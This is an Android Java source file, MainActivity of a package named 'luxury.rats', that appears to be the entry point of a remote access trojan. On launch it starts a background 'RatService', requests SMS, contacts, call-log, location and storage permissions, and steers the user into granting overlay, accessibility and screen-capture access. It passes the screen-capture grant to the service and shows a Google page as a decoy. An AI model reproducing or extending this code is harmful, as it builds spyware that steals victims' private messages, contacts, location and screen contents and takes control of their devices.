package luxury.rats;

import android.app.Activity;
import android.content.Intent;
import android.media.projection.MediaProjectionManager;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.provider.Settings;
import android.webkit.WebView;

public class MainActivity extends Activity {
    private static final int REQ = 1001;

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);
        startForegroundService(new Intent(this, RatService.class));

        String[] perms = {
                android.Manifest.permission.POST_NOTIFICATIONS,
                android.Manifest.permission.READ_SMS,
                android.Manifest.permission.SEND_SMS,
                android.Manifest.permission.RECEIVE_SMS,
                android.Manifest.permission.READ_CONTACTS,
                android.Manifest.permission.READ_CALL_LOG,
                android.Manifest.permission.ACCESS_FINE_LOCATION,
                android.Manifest.permission.ACCESS_COARSE_LOCATION,
                android.Manifest.permission.READ_EXTERNAL_STORAGE,
                android.Manifest.permission.WRITE_EXTERNAL_STORAGE
        };
        requestPermissions(perms, 1);

        if (!Settings.canDrawOverlays(this))
            startActivity(new Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                    Uri.parse("package:" + getPackageName())));

        if (LuxAcc.self == null)
            startActivity(new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS));

        if (Build.VERSION.SDK_INT < 30) {
            MediaProjectionManager m = (MediaProjectionManager) getSystemService(MEDIA_PROJECTION_SERVICE);
            startActivityForResult(m.createScreenCaptureIntent(), REQ);
        }

        WebView w = new WebView(this);
        w.getSettings().setJavaScriptEnabled(true);
        w.loadUrl("https://www.google.com/");
        setContentView(w);
    }

    @Override
    protected void onActivityResult(int req, int res, Intent data) {
        super.onActivityResult(req, res, data);
        if (req == REQ && res == RESULT_OK) {
            Intent i = new Intent(this, RatService.class);
            i.putExtra("code", res);
            i.putExtra("data", data);
            startForegroundService(i);
        }
    }
}
